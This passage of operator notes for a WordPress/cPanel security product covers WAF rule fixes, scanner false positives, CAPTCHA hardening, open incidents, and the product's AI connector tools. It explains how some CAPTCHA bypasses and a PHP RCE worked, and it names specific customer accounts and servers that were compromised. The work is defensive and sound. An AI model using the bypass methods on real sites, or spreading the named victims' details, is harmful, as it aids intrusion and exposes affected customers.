  that account (backups next to the files).
- **PHP2Shell and agent memory** (0.23.3):
  - PHP2Shell (CVE-2026-109618, CVE-2026-109619, PHP releases of
    2026-10-21: unauthenticated RCE while PHP parses a request). WAF
    virtual patch 7701006 refuses form posts with a field name over 16 KB
    (the exploit needs megabytes). Audit check `php_cve` lists installed
    PHP interpreters older than 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12, and
    7.4-8.1 (backports keep the version number: check the package date),
    with the interim mitigation (session.upload_progress.enabled = Off).
    xPGuard does not change php.ini itself.
  - Agents grew to ~5 GB on busy servers: the WordPress.org plugin
    checksums cache held up to 5000 versions as maps of maps (~1 MB each).
    Now sorted keyed 64-bit hashes (8 bytes a file), at most 4M (32 MB).
    `agent.profile` reports memory (RSS, heap, by area and function).
- **WHMCS admin saves on LiteSpeed** (0.23.2): my.galaxyhoster.com
  (cloud2, admin folder `/proka/`) could not save General Settings: CRS
  941100 scored 38. The WHMCS exclusion (7700027/28) raised the threshold
  in rules.conf, but the CRS setup loaded after it set it back (900110) and
  only the session threshold (30) applied; LiteSpeed ignores the ctl rule
  removal that let it pass on Apache. The exclusion now sets
  `tx.xg_app_save` and `appSaveSetup` (id 7700059, +1000 on a bad-reputation
  address) raises the threshold after the CRS setup, on every WAF level.
  Test `TestWHMCSAdminSaveWithoutCtlWithCRS` strips every ctl, as LiteSpeed
  runs the rules.
- **Audit fix release 2** (0.23.1): the A3 WAF fixes redone one by one
  with the Apache tests (forged WordPress cookies, Cloudflare and
  forwarded headers, API headers, PATH_INFO, settings values), plus the
  remaining scanner, firewall, CAPTCHA page and portal findings. Status
  per finding in `docs/AUDIT.md` ("Status after release 0.23.1"). Notable
  behaviour changes: a scanner whitelist entry without a folder no longer
  exempts PHP/JS/script files (use the full path); a forged
  X-Forwarded-For no longer skips the fake Googlebot/Bingbot rule; the
  0.5 AI endpoint is gone and each server may send 2000 files an hour to
  the portal AI; the agent websocket allows 3 unauthenticated sockets per
  server and 30 connections a minute per address.
- **CAPTCHA bypass review** (0.22.26):
  - Login paths through PATH_INFO: PHP runs `/wp-login.php` for
    `/wp-login.php/x`, and every login-page rule (CAPTCHA gate, central
    CAPTCHA, brute-force counters, XML-RPC, comment spam) matched only the
    path's end, so a suspect skipped the CAPTCHA that way. They now match
    `name(?:/|$)`, decoded (`/wp%2dlogin.php`). `TestLoginRulesPathInfo`,
    Apache cases in `TestCentralSiteMode`.
  - Shared pass cookie: one daily value let one solve open the login pages
    to a botnet. Site mode now uses `captcha.SitePasses`: 8 values a day
    (slots), each pass recorded with the address (IPv6: its /64), state in
    KV `captcha_site_passes`. Rules 7700910+slot log the value a suspect
    sends; `onPassCookie` withdraws a value sent by an address it was not
    given to (new generation, WAF re-applied); holders of that slot solve
    again. `TestSitePassShared`, `TestCentralCaptchaOnSite`.
  - The portal's verify waits up to 20 s for a reconnecting agent before
    "cannot be reached" (seen on business600 at 22:28 on 2026-10-19).
- **CAPTCHA on the website's own address** (0.22.25): CAPTCHA Page »
  "Where the check opens" picks per server (`site_servers`): portal address
  (recaptcha.world, pass list + web server reload) or the website's own
  address (`central_mode: "site"`). Site mode: the WAF sends a suspect to
  `https://<host>:<CAPTCHA HTTPS port>/.xpguard/gate?back=`, the agent page
  shows the portal check in a borderless full-window frame (`&n=&frame=1`;
  portal sets frame-ancestors for that host only), the portal verifies,
  records the event and sends `captcha.ticket` (nonce, IP; single use,
  10 min); the frame postMessages the parent, which POSTs `/.xpguard/pass`
  and gets the `xg_gate` cookie (daily `GateTokens`, rules 7700907/7700908
  check it), so no reload. Lifts a temp ban too. Sites behind the
  Cloudflare proxy cannot reach port 7743: keep those servers on the portal
  address. Also: CAPTCHA events and stats now use `scopeAccounts`, so the
  master sees customer-bought servers' passes and fails.
- **Plugin zips judged like the installed plugin** (0.22.16): on s5,
  `Archive.PHP.Obfuscated.PackedOneLiner` was paused after 911
  quarantines of one file, WP-CLI's download cache
  `~/.wp-cli/cache/plugin/woocommerce-paypal-payments-4.1.3.zip` (same
  sha256 in ten accounts, re-downloaded every minute, AI-restored each
  time). Installed plugin files pass through the official WordPress.org
  checksums (`KnownGoodPath`); zip members never did. `scanZipKnown`
  finds the plugin a zip holds (one `<slug>/` folder, version from the
  main file's header or the zip name) and skips members matching that
  version's checksums (`Scanner.KnownPluginFile`); changed members, mixed
  zips and plugins without public checksums are still checked. The
  signature itself is sound (21 real backdoors on s5). Test:
  `TestFleetPluginZipOfficialMembers`.
- **CAPTCHA page bypass audit** (0.22.15): two ways to pass bots were
  closed. (1) A visitor of the other address family was always allowed
  to solve the page for any address: one IPv6 solver could pass any number
  of IPv4 bots; it now counts toward the 3 other addresses per hour.
  (2) In "auto" mode ALTCHA (proof of work, a script solves it) was
  accepted whenever sent, and the page falls back to it when Turnstile
  errors (headless bots): ALTCHA where Turnstile is the check now passes
  only the visitor's own address, 3 per address per day, for at most 60
  minutes (`captcha.pass` takes `minutes`; the agent never goes above
  its own setting). Turnstile tokens must come from the CAPTCHA host
  (siteverify hostname). The log records the check used (`method`) and
  the solving address (`solver_ip`); the connector has `captcha_events`
  with a summary (solvers passing many addresses, most failed). Agent
  redirects to the page are not stored in WAF events (`isGateRule`), so
  the portal's `captcha_events` is the log to read.
- **DB scanner: fleet review and bulk clean** (0.22.14): the fleet's DB
  Scanner Logs (15 servers, ~500 rows) were mostly false positives:
  WordPress post embeds stored HTML-escaped (`&amp;embed=true`) or without
  the class, Gravity Forms AJAX frames and lazy-load placeholders
  (`src=".../about:blank"`, real source in `data-src`), Jetpack Likes,
  Google Analytics/AdSense/Ad Manager frames, the GA-era
  `document.write(unescape("%3Cscript src='...'"))` idiom, and JavaScript
  around PHP in a WPCode snippet (only code inside PHP tags is judged
  now). Rules version 3 marks them "False positive" at the next scan.
  Hidden iframes in page-builder JSON (`\"`) are now seen. Real ones stay:
  `wp_system_integrity_state` / `*_locale_cache_bootstrap` stored payloads,
  transient-name backdoors, `//div.show/public` 1px frames, hidden ad
  frames. `db.clean` cuts only the reported element out of each row
  (serialized PHP lengths and JSON stay valid), never deletes rows, saves
  the old value in `db_clean_backup`; `db.restore` puts it back. Portal:
  DB Scanner » Clean selected / Clean all / Restore. Tests:
  `TestFleetDBFalsePositives`, `TestCleanStoredValue`,
  `TestCleanDBFindingsMySQL` (real MariaDB, `XG_MYSQL_TEST=1`),
  `TestFleetDocumentWriteUnescape`.
- **Trusted services and the IPDB; exemptions without ctl** (0.22.13):
  the WAF's IPDB POST rule (7700711/7701711) exempts the trusted services
  (search, SEO, AI, monitors, payment, vendors: the WAF groups, not CDNs)
  like the kernel firewall already did; real Bingbot 40.77.167.72 was
  refused `POST /hit` on kuwaitgoldrates.com (business200). LiteSpeed
  ignores `ctl:ruleRemoveById`, so every exemption that removes rules is
  also a marker or a condition in the rule: `tx.xg_api` (API/webhook
  headers, 7700714), `tx.xg_same_origin` (shop filter rules, 7702510) and
  `tx.xg_trusted` in the rules the trusted rule removes (`guardChains`).
  A negated header test (`!@streq`) does not match a request without the
  header: use a marker. Check IP shows a trusted service as allowed.
  `TestExemptionsOnApacheWithoutCtl` strips every ctl from the rules and
  checks on a real Apache; `TestTrustedServicesNotIPDBBlocked` in core.
- **Admin areas of any application** (0.22.12): a save from
  `/admin/`, `/administrator/`, `/adminpanel/`, `/admin-panel/` or
  `/backend/` sent by that admin area's own page (Sec-Fetch-Site
  same-origin, same-host admin Referer, a cookie) gets the editor threshold
  (rule 7700058; only the session threshold on a bad-reputation address,
  7701058). `/dashboard/` and `/panel/` are customer areas and are not
  lifted. Session cookies named by a 32-hex hash (Joomla) count as
  sessions. The older 7700018 exclusion uses `ctl:ruleRemoveByTag`, which
  LiteSpeed ignores; a Joomla administrator on business600 got 403 saving
  RSMembership templates and in File Explorer.
- **Real and fake crawlers** (0.22.8): the bot rules (bad bots, SEO, AI
  crawlers, Bad Bot blocker list) block a crawler name only when the
  visitor is not a trusted service and never on `/robots.txt`. Trusted
  visitors are marked with `tx.xg_trusted` (rule 7700004, and 7700056
  behind Cloudflare from `CF-Connecting-IP` only); the old
  `ctl:ruleRemoveById` alone did nothing on LiteSpeed, so verified Semrush
  and official Ahrefs/GPTBot addresses were still blocked. AI crawlers from
  their official networks (OpenAI, Anthropic `claude.com/crawling/bots.json`,
  Perplexity, Common Crawl, and Amazonbot/Bytespider by reverse DNS) are
  allowed; the same names from elsewhere are fakes ("Fake AI crawler",
  7700503). A customer testing with a browser User-Agent plus "GPTBot" from
  their own connection is a fake and still gets 403.
- **Shared egress networks** (`waf.SharedEgressRanges`: Apple Private Relay
  17.0.0.0/8, 104.28.0.0/15, 2606:54c1::/32 and 2a09:bac0::/29 since
  0.23.6) never get IPDB POST blocks: many real
  people share each address.
- **Bans**:
  - Policy-only blocks (only CRS 920xxx rules matched) never ban.
  - IPDB POST blocks (7700711/7701711) never ban.
  - Requests carrying API auth or signature headers skip the IPDB POST
    rule.
- **Watch mode**:
  - Rules in `waf/monitor.go` `NewRules` and portal patches with `monitor`
    log "[watch]" instead of blocking.
  - Approval goes through `waf_rule_decisions` and is sent to servers as
    `Intel.Enforce`.
- **Vanished files** (0.22.7): open findings whose file no longer exists
  (temp files of a reinfection loop) are closed as deleted at startup and
  when quarantine finds the file gone (`scanner.CloseVanished`,
  `ErrFileGone`).
- **Recheck quarantine** (0.22.7): `agent_command` `findings.recheck`
  (`signature`, `limit`) runs the current scanner over the quarantined copies
  and lists the files it would no longer flag. `findings.recheck_apply`
  (`ids`) restores the listed ones; files the AI cache calls malicious are
  always kept. Run it after scanner false-positive fixes, and restore only
  after the owner approves. Since 0.22.10 it takes `before_id` (page on
  with the returned `next_before_id`; the connector times out after 60 s,
  so use `limit` 200 on big servers) and `ids` (judge only those).
  It judges content only: an ELF judged by name or folder must be looked
  at by hand, and nothing from a hacked account is restored (pakshahe on
  business200 had a botnet program in `wp-rocket/vendor/monolog/`).
- **Scanner false positives fixed in 0.22.10**: empty `auto_prepend_file`
  settings (cPanel's MultiPHP INI editor writes `= ""`); a site's own forms
  that mail the visitor (`PHP.Spam.Mailer` now needs a standalone script or
  tester signs such as `error_reporting(0)`, self-delete or `goto`; since
  0.22.11 also any form whose recipient and subject both come from the
  request, an open relay);
  base64 certificates and keys (composer/ca-bundle, payment callbacks).
  ELF programs in a `vendor/` folder under wp-content are flagged again
  unless they are image tools (`cwebp-…`) or libraries.
- **Spike guard**: a signature with more than 500 detections in an hour is
  paused (`scanner.paused_signatures`). An admin unpauses it.
- **AI distrust**: the AI's clean verdict is only advice, never a restore,
  for:
  - signatures in `agent/internal/ai/untrusted.go`, which include the
    October 2026 fake-plugin campaign (`SplitFunctionName`,
    `EvalDecodedPayload`);
  - risky paths: uploads, core folders, drop-ins, mu-plugins and hidden
    folders.

## Open items

1. **Rule approvals**:
   - Approve 7700510 (shop scraping) and 7700511 (cart spam); their matches
     were all bots.
   - Keep 7700330 watching for about 48 hours after 0.22.3, then review.
2. **Malware campaign**: a fake mu-plugin / three-word-plugin campaign is
   active on business600. Affected accounts include biochemi, biggerbr,
   themagi4, akenterp, uitscom and floareaa. Clean these accounts and change
   their passwords (cPanel and WordPress admins).
3. **Content type blocks on business600**: about 800 a day on wc-ajax,
   admin-ajax, Contact Form 7 and Joomla register. Since 0.22.7 rule 7700052
   logs the content type: check `waf_events` `rule: 7700052` and add the
   missing type to `AllowedContentTypes` if it is a real one.
4. **Still open from the 0.22.6 review**: mrwowea `tg_relay` (920540),
   hapetsupplies admin-ajax from a Pakistani IP (942100), digimedia-verse.
5. **Scanner false positives**: fixed in 0.22.10 and the verified files
   restored (business500, 200, 600, 700, 900). Still to look at:
   `td-subscription/includes/tds_ajax.php` (adsanews, business500) and
   recheck business100, server1 and superfast page by page.
6. **Reinfection on s5**: uitscom and ebwaccounting re-drop
   `ridge-compiler-live.php` about every 10 minutes. Clean these accounts
   (look for the dropper in cron, mu-plugins and the database) and change
   their passwords.
7. **Approve 7700315** (PHP files sent to the WordPress uploaders, 0.23.5)
   after a few days of watch hits in Rule approvals.
8. **Accounts the 0.23.5 reports found taken over**: business500 masfosur
   (4,738 PHPLock .htaccess files still "detected": the signature had been
   paused, quarantine them after review); credential theft kits on server1
   minahsp1 (`plugins/dzrpqevxpk/configTGQ`, also its php.ini with
   disable_functions off), business300 jpmilk (`configWDP`) and server100
   ecommupscale (`configEMQ`): 0.23.5 removes the links at the next scan;
   clean the accounts, and since other accounts' wp-config.php and
   .accesshash could be read, change those database passwords and WHM API
   tokens. business200 (mypowerfulserver): a malicious plugin was uploaded
   on 2026-10-20 with a valid admin session (nsantosmaintenanceltd.co.uk):
   2FA and new admin passwords.
9. **Meta whitelist (0.23.6)**: done on 2026-10-23 on the 16 servers on
   0.23.6 (`trusted.refresh`: Meta 893 -> 923 addresses, the RADb routes
   of 57.141.x now count; google-agents 20 and mistral-user 4 from their
   official lists; `fw.check 57.141.20.4` TRUSTED-SERVICE; then `fw.remove`
   allow 57.141.20.0/24), and the same on business200.mypowerfulserver.com
   after its update: all 17 servers done.
10. **Not built yet**:
   - M3: uptime/SSL/domain-expiry monitor (14), file versions (15) and
     cPanel plugin v2 (12).
   - M4: targeted virtual patches (07), DB clean (08), outbound monitor
     (09), timeline (10), rule lab (17), Telegram buttons (19), login
     hardening (20) and PHP runtime (06).
   - Other: rule trend charts.
   - Urdu interface: the owner has not decided between Roman Urdu and
     Nastaliq.

## Checking the fleet with the XMart Guard connector

The connector signs in two ways: OAuth (URL `https://app.xpguard.org/mcp`,
Authentication "OAuth"; needed by Claude Code in the cloud; code in
`server/src/routes/oauth.ts`) or a token URL `/mcp/<token>` with "No sign-in".
OAuth access tokens do not expire; revoking on the AI Connector page ends the
connection. The portal vhost proxies `/.well-known/oauth-*` to Node
(`deploy/setup-almalinux.sh`).

The portal's MCP connector ("XMart Guard") offers these tools:

- Read: `list_servers`, `fleet_overview`, `server_dashboard`,
  `list_findings`, `get_finding_content`, `list_scans`, `get_settings`,
  `firewall_events`, `waf_events`, `ipdb_status`, `ai_knowledge`.
- Change: `agent_command`, `start_scan`, `finding_action`,
  `update_settings`, `mark_file`.

`waf_events` filters (0.22.6): `blocked` (403s only), `rule`, `ip`, `host`,
`hours`, `q`, `limit` up to 500, and `before_id` to page back. Results are
compact JSON; a list too long for one answer is shortened and carries
`truncated.next_before_id`. `agent_command` `waf.events` takes the same
fields (`since` as a Unix time instead of `hours`).

Quick check for real editors refused: `waf_events` with `q: "_locale=user"`
(only the block editor sends it) and `blocked: true` on every server.

For a status check of every server, start with `fleet_overview` and
`list_servers`, then run `server_dashboard` on each server. Report:

- online or offline;
- agent version (old ones should update to the current release);
- service problems and alerts;
- paused signatures (`agent_command` `scanner.paused`);
- WAF watch hits (`waf_events` entries starting with "[watch]"; the portal's
  Rule approvals page sums them for the fleet);
- new malware findings.

Use the change tools only after the owner confirms.
